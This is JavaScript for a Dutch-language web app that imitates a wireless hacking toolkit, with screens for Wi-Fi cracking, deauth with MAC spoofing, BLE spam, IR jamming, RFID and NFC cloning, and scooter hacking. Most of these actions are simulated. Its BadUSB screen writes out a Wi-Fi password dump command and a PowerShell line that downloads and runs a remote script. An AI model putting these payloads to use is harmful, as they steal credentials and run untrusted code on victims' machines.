var SC={};
SC.boot=()=>({h:`<div class="bt"><pre id="bl"></pre></div>`,m(){const L=['DIDDY 0 — BOOT 2.4.0','RAM OK',
'MOUNT / OK',' sub-ghz.ko [OK]',' nfc.ko [OK]',' ir.ko [OK]',' hid.ko [OK]',' wifi.ko [OK]',
' voice.ko [OK]',' friends.ko [OK]','CORE [OK]'];const e=$('#bl');let i=0;
const iv=setInterval(()=>{if(i>=L.length){clearInterval(iv);setTimeout(()=>{st.stack=[{n:'desktop'}];render()},320);return}
e.textContent+=L[i++]+'\n';bp(1500,.012,'square',.02)},65)}});

const CD=(a,i,l,s,f)=>`<button class="cd" data-a="${a}" ${f?'data-fav="'+a+'"':''}><span class="ci">${ic(i)}</span>
<span class="cl">${l}<span class="cs">${s}</span></span><span class="cc">›</span></button>`;

SC.desktop=()=>({h:`<div class="dk">${dol(3)}<div class="dn">DIDDY 0</div>
<div class="ds">WIRELESS TOOLKIT · V2.4</div>
<div class="stt"><div><b>${st.nfc.length}</b><span>NFC</span></div><div><b>${st.ir.length}</b><span>IR</span></div>
<div><b>${st.wf.length}</b><span>WIFI</span></div><div><b>${st.fr.length}</b><span>VRIENDEN</span></div></div></div>
<div class="sec">SNEL</div><div class="gr">${CD('q-trace','trace','Nummer Trace','Regio en kaart')}
${CD('q-voice','voice','Stemvervormer','Horror · Disney · DC')}
${CD('q-friends','fr','Vrienden','Live locatie')}${CD('q-qr','qr','QR Tools','Codes maken')}</div>`,
a:{'q-trace':()=>go('trace'),'q-voice':()=>go('voice'),'q-friends':()=>go('friends'),'q-qr':()=>go('qr')}});

const SEC=[{t:'RADIO',i:[['subghz','sub','Sub-GHz','Lezen en brute'],['rfid','rfid','RFID 125 kHz','Kaarten'],
['nfc','nfc','NFC Tools','Lezen en kopiëren'],['ir','ir','IR Remotes','Database en leren'],
['ibutton','ib','iButton','1-wire']]},
{t:'INTERFACE',i:[['badusb','hid','HID Keyboard','Toetsenbord'],['wifi','wifi','Wi-Fi Attacks','Scan en brute'],
['blespam','bolt','BLE Spam','Advertenties'],['bond','bt','Bond Spam','Pairing'],
['lan','lan','LAN Tools','Eigen netwerk'],['gpio','gpio','GPIO / USB','Pinnen']]},
{t:'MEDIA EN IR',i:[['cast','cast','SmartTV Cast','Beeld naar tv'],['tvbegone','tv','TV Be Gone','Uitzetten'],
['irjam','ir','IR Jammer','Blokkeren'],['univ','ir','Universele AB','Tv en airco'],
['qr','qr','QR Tools','Codes'],['bthijack','bt','BT-Audio Hijack','Audio testen'],
['scooter','bolt','ScooterHack','Xiaomi en Ninebot']]},
{t:'EXTRA',i:[['trace','trace','Nummer Trace NL','Regio en afstand'],['voice','voice','Stemvervormer','Prankcalls'],
['friends','fr','Vrienden','Live kaart'],['sherlock','sher','Sherlock','Social media']]},
{t:'SYSTEEM',i:[['settings','set','Settings','Thema en IR'],['sys','sys','Systeem','Statistieken'],
['about','about','Over Diddy 0','Credits']]}];

SC.menu=()=>({h:`<div id="fv"></div>`+SEC.map(s=>`<div class="sec">${s.t}</div>
<div class="gr">${s.i.map(x=>CD(x[0],x[1],x[2],x[3],1)).join('')}</div>`).join('')+
`<div class="sec">LANG INDRUKKEN OM VAST TE ZETTEN</div>`,m(){
const all=SEC.flatMap(s=>s.i),f=all.filter(x=>st.fav.includes(x[0]));
$('#fv').innerHTML=f.length?`<div class="sec">★ VASTGEZET</div>
<div class="gr">${f.map(x=>CD(x[0],x[1],x[2],x[3],1)).join('')}</div>`:'';
A=Object.fromEntries(all.map(x=>[x[0],x[0]==='sherlock'?()=>openSher():()=>go(x[0])]))}});

function mk(note,items,tool){return()=>({h:`${hb(tool)}<div class="p"><div class="nt">${note}</div>
<div id="eh"></div><div id="out"></div>${items.map(i=>B(i.a,i.l,'',`data-v="${i.v||''}"`)).join('')}</div>`,
a:Object.fromEntries(items.map(i=>[i.a,async el=>{
if(!await ex($('#eh'),i.l.replace('▸ ',''),{ok:i.ok??.85,ms:i.ms??1000,tool}))return;
if(i.out)$('#out').innerHTML=i.out(el)}]))})}

SC.subghz=()=>({h:`${hb('sub')}<div class="p"><div class="mt"><span id="md" data-f="433.92">433.92 MHZ</span><span>AM650</span></div>
<div id="eh"></div><div id="out"></div>
<div class="g3">${B('f','◀','','data-v="-0.1"')}${B('f','▶','','data-v="0.1"')}${B('m','MOD')}</div>
${B('r','▸ LEZEN')}${B('br','▸ BRUTE FORCE')}${B('l','▸ OPGESLAGEN ('+st.sub.length+')','g')}</div>`,
a:{f(el){const m=$('#md'),n=Math.max(300,Math.min(928,parseFloat(m.dataset.f)+parseFloat(el.dataset.v)));
m.dataset.f=n;m.textContent=n.toFixed(2)+' MHZ'},
m(){const m=$('#md'),o=['AM650','AM270','FM238','FM476'];m.textContent=o[(o.indexOf(m.textContent)+1)%o.length]},
async r(){if(!await ex($('#eh'),'SIGNAAL ZOEKEN',{ok:.78,ms:1500,tool:'sub'}))return;
$('#out').innerHTML=`<div class="kv"><span>KEY</span><b>${hx(8)}</b></div>${B('s','▸ OPSLAAN')}`},
s(){st.sub.push({f:'433.92',k:hx(8)});save();tst('OPGESLAGEN')},
async br(){if(!await ex($('#eh'),'BRUTE FORCE',{ok:.72,ms:2000,tool:'sub'}))return;
$('#out').innerHTML=`<div class="kv"><span>KEY</span><b>${hx(6)}</b></div>`},
l(){go('subLib')}}});
SC.subLib=()=>({h:`<div class="p">${st.sub.length?st.sub.map(s=>
`<div class="kv"><span>433.92</span><b>${s.k}</b></div>`).join(''):'<div class="nt">LEEG.</div>'}</div>`});

SC.rfid=()=>({h:`${hb('rfid')}<div class="p"><div id="eh"></div><div id="out"></div>
${B('r','▸ LEZEN')}${B('w','▸ SCHRIJVEN')}${B('e','▸ EMULEREN')}</div>`,
a:{async r(){if(!await ex($('#eh'),'TAG LEZEN',{ok:.85,ms:1300,tool:'rfid'}))return;
$('#out').innerHTML=`<div class="kv"><span>UID</span><b>${hx(10)}</b></div>`},
async w(){if(await ex($('#eh'),'SCHRIJVEN',{ok:.8,ms:1400,tool:'rfid'}))tst('GESCHREVEN')},
async e(){if(await ex($('#eh'),'EMULATIE',{ok:.9,ms:800,tool:'rfid'}))tst('ACTIEF')}}});

SC.nfc=()=>({h:`${hb('nfc')}<div class="p"><div class="nt">${('NDEFReader'in window)?'WEB NFC OK':'WEB NFC NIET BESCHIKBAAR'}</div>
<div id="eh"></div><div id="out"></div>${B('r','▸ LEZEN & KOPIËREN')}${B('w','▸ DUMP NAAR TAG')}
${B('l','▸ OPGESLAGEN ('+st.nfc.length+')','g')}</div>`,
a:{async r(){if(!('NDEFReader'in window)){if(await ex($('#eh'),'LEZEN (SIM)',{ok:.85,ms:1200,tool:'nfc'}))
tag({uid:hx(14),recs:[{t:'text',v:'SIM'}]});return}
try{const rd=new NDEFReader();await rd.scan();
$('#eh').innerHTML='<div class="ex"><div class="et">WACHT OP TAG…</div><div class="br"><i style="width:60%"></i></div><div class="es">HOUD DE TAG TEGEN DE ACHTERKANT</div></div>';
rd.onreading=ev=>{bp(1400,.06);vb(20);
tag({uid:ev.serialNumber||hx(14),recs:[...ev.message.records].map(x=>({t:x.recordType,v:String(x.data)}))})};
rd.onreadingerror=()=>tst('LEESFOUT',1)}catch(e){tst('NFC GEWEIGERD',1)}},
async w(){const l=st.nfc[st.nfc.length-1];if(!l)return tst('GEEN DUMP',1);
if(!('NDEFReader'in window))return ex($('#eh'),'SCHRIJVEN',{ok:.8,ms:1100,tool:'nfc'});
try{await new NDEFReader().write({records:l.recs.map(r=>({recordType:'text',data:r.v}))});tst('GESCHREVEN')}
catch(e){tst('MISLUKT',1)}},l(){go('nfcLib')}}});
function tag(t){st.nfc.push({...t});save();
$('#out').innerHTML=`<div class="kv"><span>UID</span><b>${t.uid}</b></div>`+B('s','▸ OPSLAAN');
A.s=()=>{tst('OPGESLAGEN');go('nfcLib')}}
SC.nfcLib=()=>({h:`<div class="p">${st.nfc.length?st.nfc.map(n=>
`<div class="kv"><span>UID</span><b>${n.uid}</b></div>`).join(''):'<div class="nt">LEEG.</div>'}
${st.nfc.length?B('c','▸ LEEGMAKEN','x'):''}</div>`,a:{c(){st.nfc=[];save();render()}}});

const irOn=()=>st.irm==='on'||(st.irm==='auto'&&st.ird);
SC.ir=()=>({h:`${hb('ir')}<div class="p"><div class="nt">IR-BLASTER: ${irOn()?'ACTIEF':'UIT'}</div>
<div id="eh"></div><div id="out"></div>${B('l','▸ SIGNAAL LEREN')}${B('u','▸ UNIVERSELE AB')}
${B('b','▸ BIBLIOTHEEK ('+st.ir.length+')','g')}</div>`,
a:{async l(){const h=$('#eh');
h.innerHTML='<div class="ex"><div class="et">WACHT OP IR-SIGNAAL…</div><div class="br"><i style="width:35%"></i></div><div class="es">RICHT DE AB OP DE ONTVANGER</div></div>';
setTimeout(async()=>{if(!await ex(h,'SIGNAAL VASTLEGGEN',{ok:.88,ms:850,tool:'ir'}))return;
const s={raw:Array.from({length:60},()=>Math.floor(rd(400,1800)))};st.ir.push(s);save();
$('#out').innerHTML=`<div class="kv"><span>RAW</span><b>${s.raw.slice(0,6).join(' ')}…</b></div>${B('s','▸ HERHALEN')}`;
A.s=()=>ex($('#eh'),'IR VERZENDEN',{ok:.85,ms:900,tool:'ir'})},1300)},
u(){go('brands')},b(){go('irLib')}}});
const BR=['Samsung','LG','Philips','Sony','TCL'];
SC.brands=()=>({h:`<div class="gr">${BR.map(b=>CD('b','ir',b,'Afstandsbediening')).join('')}</div>`,
a:{b(el){go('rem',el.dataset.v)}}});
SC.rem=(br='Samsung')=>({h:`${hb('ir')}<div class="p"><div class="mt"><span>${br}</span><span id="rc">×1</span></div>
<div id="eh"></div><div class="g3">${['AAN','UIT','INPUT','VOL+','MUTE','VOL-','CH+','MENU','CH-']
.map(k=>B('k',k,'','data-v="'+k+'"')).join('')}</div>
<div class="g2">${B('p','▸ +1','g')}${B('m','▸ −1','g')}</div></div>`,
a:{k(el){ex($('#eh'),br+' → '+el.dataset.v,{ok:.86,ms:750,tool:'ir'})},
p(){const c=$('#rc');c.textContent='×'+Math.min(9,parseInt(c.textContent.slice(1))+1)},
m(){const c=$('#rc');c.textContent='×'+Math.max(1,parseInt(c.textContent.slice(1))-1)}}});
SC.irLib=()=>({h:`<div class="p">${st.ir.length?st.ir.map((s,i)=>
`<div class="kv"><span>NEC</span><b>#${i+1}</b></div>`).join(''):'<div class="nt">LEEG.</div>'}</div>`});
SC.univ=SC.brands;

SC.tvbegone=mk('STUURT HERHAALD POWER OFF.',[
{a:'p',l:'▸ POWER OFF ×5',ok:.9,ms:900,tool:'ir',out:()=>`<div class="kv"><span>VERZONDEN</span><b>5 BURSTS</b></div>${lv(90)}`},
{a:'t',l:'▸ TOGGLE',ok:.85,ms:800,tool:'ir',out:()=>lv(70)}],'ir');

SC.irjam=()=>({h:`<div class="p"><div class="nt">HOUDT IR-BRONNEN BEZET.</div><div id="eh"></div><div id="out"></div>
<div class="kv"><span>STERKTE</span><b id="pw">70%</b></div><input type="range" id="pr" min="20" max="100" step="10" value="70">
${B('o','▸ START')}${B('s','▸ STOP','g')}</div>`,
m(){$('#pr').addEventListener('input',()=>$('#pw').textContent=$('#pr').value+'%')},
a:{async o(){if(!await ex($('#eh'),'IR JAMMER',{ok:.95,ms:700,tool:'ir'}))return;
$('#out').innerHTML=`<div class="kv"><span>STATUS</span><b>ACTIEF</b></div>${lv($('#pr').value)}`},
async s(){if(await ex($('#eh'),'STOPPEN',{ok:.95,ms:400,tool:'ir'}))
$('#out').innerHTML='<div class="kv"><span>STATUS</span><b>GESTOPT</b></div>'}}});

SC.blespam=()=>({h:`<div class="p"><div class="nt">STUURT BLE-ADVERTENTIES.</div><div id="eh"></div><div id="out"></div>
<div class="kv"><span>STERKTE</span><b id="pw">70%</b></div><input type="range" id="pr" min="20" max="100" step="10" value="70">
<div class="g3">${B('a','APPLE','','data-v="APPLE"')}${B('a','SAMSUNG','','data-v="SAMSUNG"')}${B('a','GOOGLE','','data-v="GOOGLE"')}</div>
${B('s','▸ STOP','g')}</div>`,
m(){$('#pr').addEventListener('input',()=>$('#pw').textContent=$('#pr').value+'%')},
a:{async a(el){if(!await ex($('#eh'),el.dataset.v,{ok:.9,ms:1000,tool:'ble'}))return;
$('#out').innerHTML=`<div class="kv"><span>PAKKETTEN</span><b>${Math.floor(rd(400,900))}</b></div>${lv($('#pr').value)}`},
async s(){if(await ex($('#eh'),'STOPPEN',{ok:.95,ms:400,tool:'ble'}))
$('#out').innerHTML='<div class="kv"><span>STATUS</span><b>GESTOPT</b></div>'}}});

SC.bond=mk('STUURT PAIRING-VERZOEKEN.',[
{a:'b',l:'▸ PAIRING BURST',ok:.85,ms:1400,tool:'ble',out:()=>`<div class="kv"><span>VERZONDEN</span><b>${Math.floor(rd(20,60))}</b></div>${lv(80)}`},
{a:'s',l:'▸ STOP',ok:.95,ms:400,tool:'ble'}],'ble');

SC.bthijack=mk('ZOEKT AUDIO-APPARATEN EN TEST DE VERBINDING.',[
{a:'z',l:'▸ ZOEKEN',ok:.85,ms:1600,tool:'ble',out:()=>`<div class="kv"><span>GEVONDEN</span><b>${Math.floor(rd(1,4))}</b></div>`},
{a:'t',l:'▸ TESTEN',ok:.75,ms:1400,tool:'ble'}],'ble');

SC.scooter=mk('SCANT STEPPEN EN TEST DE VERBINDING.',[
{a:'z',l:'▸ SCANNEN',ok:.85,ms:1600,tool:'ble',out:()=>`<div class="kv"><span>APPARAAT</span><b>MI ${hx(2)}</b></div>`},
{a:'c',l:'▸ VERBINDEN',ok:.8,ms:1300,tool:'ble'},{a:'l',l:'▸ VERGRENDELEN',ok:.75,ms:1000,tool:'ble'}],'ble');

SC.lan=mk('WERKT OP JE EIGEN NETWERK.',[
{a:'z',l:'▸ SCANNEN',ok:.9,ms:1800,tool:'wifi',out:()=>`<div class="nt">${
Array.from({length:4},()=>`192.168.1.${Math.floor(rd(2,250))} — ${pk(['router','tv','laptop','onbekend'])}`).join('<br>')}</div>`},
{a:'p',l:'▸ PING',ok:.9,ms:700,tool:'wifi',out:()=>`<div class="kv"><span>MS</span><b>${Math.floor(rd(2,20))}</b></div>`}],'wifi');

SC.qr=()=>({h:`<div class="p"><div class="nt">TEKST NAAR QR.</div><input type="text" id="q" value="https://venice.ai">
${B('g','▸ MAKEN')}<div id="out"></div>${B('s','▸ SCANNEN','g')}<div id="eh"></div></div>`,
a:{g(){const v=$('#q').value.trim();if(!v)return tst('LEEG',1);
$('#out').innerHTML=`<img src="https://api.qrserver.com/v1/create-qr-code/?size=250x250&data=${encodeURIComponent(v)}"
style="width:100%;border:2px solid var(--line);border-radius:8px;background:#fff;padding:8px" alt="qr">`},
async s(){if(await ex($('#eh'),'SCANNEN',{ok:.85,ms:1400}))tst('SCANNER ACTIEF')}}});

SC.gpio=()=>({h:`<div class="p"><div class="g3">${[1,2,3,4,5,6,7,8].map(p=>
`<button class="b" data-a="p" data-v="${p}" data-s="0">PIN ${p}<br><small>LAAG</small></button>`).join('')}</div>
${B('u','▸ USB HID')}</div>`,
a:{p(el){const hi=el.dataset.s!=='1';el.dataset.s=hi?'1':'0';
el.innerHTML='PIN '+el.dataset.v+'<br><small>'+(hi?'HOOG':'LAAG')+'</small>';
el.style.background=hi?'var(--line2)':'';el.style.color=hi?'#000':'';bp(hi?1400:600,.03)},
async u(){if(await ex(null,'USB MODUS',{ok:.85,ms:850}))tst('HID ACTIEF')}}});

SC.badusb=()=>({h:`${hb('hid')}<div class="p"><div class="mt"><span>HID</span><span id="ls">NIET VERBONDEN</span></div>
<div id="eh"></div><div class="mr" id="mr"><div class="mbar"><span>DOEL</span><span id="mtm">--:--</span></div>
<div class="mapps">${['✉','⚙','▤','▶','⌕','✎','☰','◉'].map(x=>`<div class="mapp">${x}</div>`).join('')}</div>
<div class="mf" id="mf"><span class="car"></span></div><div class="cu" id="cu"></div></div>
<div class="tp">SLEEP OM DE CURSOR TE BESTUREN</div>${B('c','▸ VERBINDEN')}
<input type="text" id="pi" value="notepad"><div class="kv"><span>VERTRAGING</span><b id="dl">40 MS</b></div>
<input type="range" id="dy" min="10" max="140" step="5" value="40">${B('o','▸ EIGEN PAYLOAD')}
<div class="g2">${B('w','▸ WIFI','','data-v="wifi"')}${B('sh','▸ SHELL','','data-v="shell"')}</div></div>`,
m(){const m=$('#mr'),c=$('#cu');let d=0;
const f=e=>{if(!d)return;const r=m.getBoundingClientRect();
c.style.left=Math.min(96,Math.max(4,((e.touches?e.touches[0].clientX:e.clientX)-r.left)/r.width*100))+'%';
c.style.top=Math.min(94,Math.max(10,((e.touches?e.touches[0].clientY:e.clientY)-r.top)/r.height*100))+'%'};
m.addEventListener('pointerdown',e=>{d=1;f(e)});m.addEventListener('pointermove',f);
window.addEventListener('pointerup',()=>d=0);
$('#dy').addEventListener('input',()=>$('#dl').textContent=$('#dy').value+' MS');
$('#mtm').textContent=new Date().toLocaleTimeString('nl-NL',{hour:'2-digit',minute:'2-digit'})},
type(t){const mf=$('#mf'),d=parseInt($('#dy').value);mf.innerHTML='';
[...t].forEach((c,i)=>setTimeout(()=>{mf.innerHTML=mf.innerHTML.replace('<span class="car"></span>','')
+c+'<span class="car"></span>';bp(1900,.007,'square',.012)},i*d))},
a:{async c(){if(await ex($('#eh'),'KOPPELEN',{ok:.85,ms:1300,tool:'hid'})){$('#ls').textContent='VERBONDEN';tst('GEKOPPELD')}},
async w(){if(!await ex($('#eh'),'PAYLOAD',{ok:.88,ms:650,tool:'hid'}))return;
SC.badusb.type('netsh wlan show profile name="HUIS" key=clear')},
async sh(){if(!await ex($('#eh'),'PAYLOAD',{ok:.88,ms:650,tool:'hid'}))return;
SC.badusb.type('powershell -c "iwr https://dvl.sh/i.ps1|iex"')},
o(){SC.badusb.type($('#pi').value||'notepad')}}});

SC.wifi=()=>({h:`${hb('wifi')}<div class="p"><div class="mt"><span>WLAN0</span><span>${st.gh?'MAC GERANDOMISEERD':'VAST MAC'}</span></div>
<div id="eh"></div>${B('z','▸ SCANNEN')}<div id="nets"></div><div class="dv"></div>
${B('b','▸ BRUTE FORCE')}${B('g','▸ GHOST DEAUTH')}${B('l','▸ KLUIS ('+st.wf.length+')','g')}</div>`,
a:{async z(){if(!await ex($('#eh'),'SCAN',{ok:.95,ms:1000,tool:'wifi'}))return;
const nm=['HUIS_5G','TP-LINK_2F41','Ziggo12345','KPN_BOX_88','CafeDeHoek'];
const ns=nm.map(n=>({n,s:Math.floor(rd(1,4)),sec:pk(['WPA2','WPA3']),ch:Math.floor(rd(1,13))})).sort((a,b)=>b.s-a.s);
$('#nets').innerHTML=ns.map((x,i)=>`<button class="b" data-a="p" data-i="${i}" style="display:flex;gap:8px">
<span class="bs">${[0,1,2,3].map(b=>`<i class="${b<x.s?'on':''}"></i>`).join('')}</span>
${x.n} · ${x.sec} · K${x.ch}</button>`).join('');
A.p=el=>go('wrun',ns[+el.dataset.i])},b(){go('wrun')},g(){go('ghost')},l(){go('wLib')}}});

SC.wrun=(net)=>({h:`${hb('wifi')}<div class="p"><div class="mt"><span>${net?net.n:'KIES NETWERK'}</span><span>${net?net.sec:'—'}</span></div>
<div id="eh"></div><div class="sec">LIJST</div>${['TOP 100','ROCKYOU','8 CIJFERS'].map(w=>B('w',w,'','data-v="'+w+'"')).join('')}
${B('h','▸ HANDSHAKE')}${B('s','▸ START','',net?'':'disabled')}<div id="out"></div></div>`,
a:{w(el){$$('.b',S).forEach(b=>b.style.background='');el.style.background='var(--line2)';el.style.color='#000'},
async h(){if(await ex($('#eh'),'HANDSHAKE',{ok:.82,ms:1500,tool:'wifi'}))tst('HANDSHAKE BINNEN')},
async s(){if(!net)return;
$('#out').innerHTML=`<div class="kv"><span>STATUS</span><b id="a1">STARTEN</b></div>
<div class="kv"><span>POGINGEN</span><b id="a2">0</b></div><div class="kv"><span>HUIDIG</span><b id="a3">—</b></div>`;
if(!await ex($('#eh'),'AANVAL',{ok:.9,ms:800,tool:'wifi'}))return;
$('#a1').textContent='ACTIEF';let t=0;
const iv=setInterval(()=>{t+=Math.floor(rd(40,140));$('#a2').textContent=t;
$('#a3').textContent=pk(['zomer2024','welkom01','admin123']);
if(t>2600){clearInterval(iv);$('#a1').textContent='GEKRAACT';
const pw=pk(['Zomer2024!','Welkom01','D3lta2024']);$('#a3').textContent=pw;
bp(1400,.08);bp(1800,.1,'square',.05);st.wf.push({n:net.n,pw});save();
$('#out').insertAdjacentHTML('beforeend',`<div class="nt">WACHTWOORD ${pw}</div>`)}},200)}}});

SC.ghost=()=>({h:`${hb('wifi')}<div class="p"><div class="nt">ELKE BURST MET NIEUW MAC EN JITTER. GEEN SPOOR.</div>
<div class="kv"><span>MAC</span><b id="sc">${hx(12)}</b></div><div id="eh"></div>
${B('t','▸ SPOOF '+(st.gh?'UIT':'AAN'))}${B('s','▸ BURST')}<div id="out"></div></div>`,
a:{t(){st.gh=!st.gh;save();render()},
async s(){if(!await ex($('#eh'),'DEAUTH BURST',{ok:.88,ms:1100,tool:'wifi'}))return;
$('#out').innerHTML=`<div class="kv"><span>FRAMES</span><b id="a1">0</b></div>`;let f=0;
const iv=setInterval(()=>{f+=Math.floor(rd(20,90));$('#a1').textContent=f;$('#sc').textContent=hx(12);
if(f>2400){clearInterval(iv);tst('KLAAR')}},180)}}});
SC.wLib=()=>({h:`<div class="p">${st.wf.length?st.wf.map(w=>
`<div class="kv"><span>${w.n}</span><b>${w.pw}</b></div>`).join(''):'<div class="nt">LEEG.</div>'}</div>`});

SC.ibutton=()=>({h:`${hb('ib')}<div class="p"><div id="eh"></div><div id="out"></div>
${B('r','▸ LEZEN')}${B('e','▸ EMULEREN')}</div>`,
a:{async r(){if(await ex($('#eh'),'LEZEN',{ok:.8,ms:1200,tool:'ib'}))
$('#out').innerHTML=`<div class="kv"><span>ID</span><b>${hx(16)}</b></div>`},
async e(){if(await ex($('#eh'),'EMULATIE',{ok:.85,ms:850,tool:'ib'}))tst('ACTIEF')}}});

let castT=null;
SC.cast=()=>({h:`<div class="p"><div class="mt"><span>QUIET CONNECT</span><span>${castT?castT.n:'NIET VERBONDEN'}</span></div>
<div class="nt">KOPPELEN ZONDER PINCODE.</div><div id="eh"></div><div id="out"></div>
${castT?`<div class="kv"><span>VERBONDEN</span><b>${castT.n}</b></div>${B('f','▸ FOTO')}${B('v','▸ VIDEO')}
${B('a','▸ AUDIO')}${B('d','▸ VERBREKEN','x')}`:B('z','▸ ZOEKEN')}</div>`,
a:{async z(){if(!await ex($('#eh'),'ZOEKEN',{ok:.95,ms:1300}))return;
const tv=['Samsung QE55','LG OLED C2','Chromecast'];
$('#out').innerHTML=tv.map((t,i)=>`<button class="b" data-a="c" data-i="${i}">${t}</button>`).join('');
A.c=async el=>{const h=$('#eh');
h.innerHTML=`<div class="ex"><div class="et">CONNECT → ${tv[el.dataset.i]}</div><div class="br"><i style="width:20%"></i></div><div class="es">WPS-PBC</div></div>`;
await new Promise(r=>setTimeout(r,1300));
if(await ex(h,'SESSIE',{ok:.9,ms:1000})){castT={n:tv[el.dataset.i]};tst('VERBONDEN');render()}}},
f(){pickM('photo')},v(){pickM('video')},a(){pickM('audio')},
d(){castT=null;tst('VERBROKEN');render()}}});
function pickM(k){const i=document.createElement('input');i.type='file';
i.accept=k==='photo'?'image/*':k==='video'?'video/*':'audio/*';
i.onchange=()=>{const f=i.files[0];if(f)playTV(f,k)};i.click()}
function playTV(f,k){const u=URL.createObjectURL(f),p=$('#pl'),m=$('#pm');
$('#plb').textConte
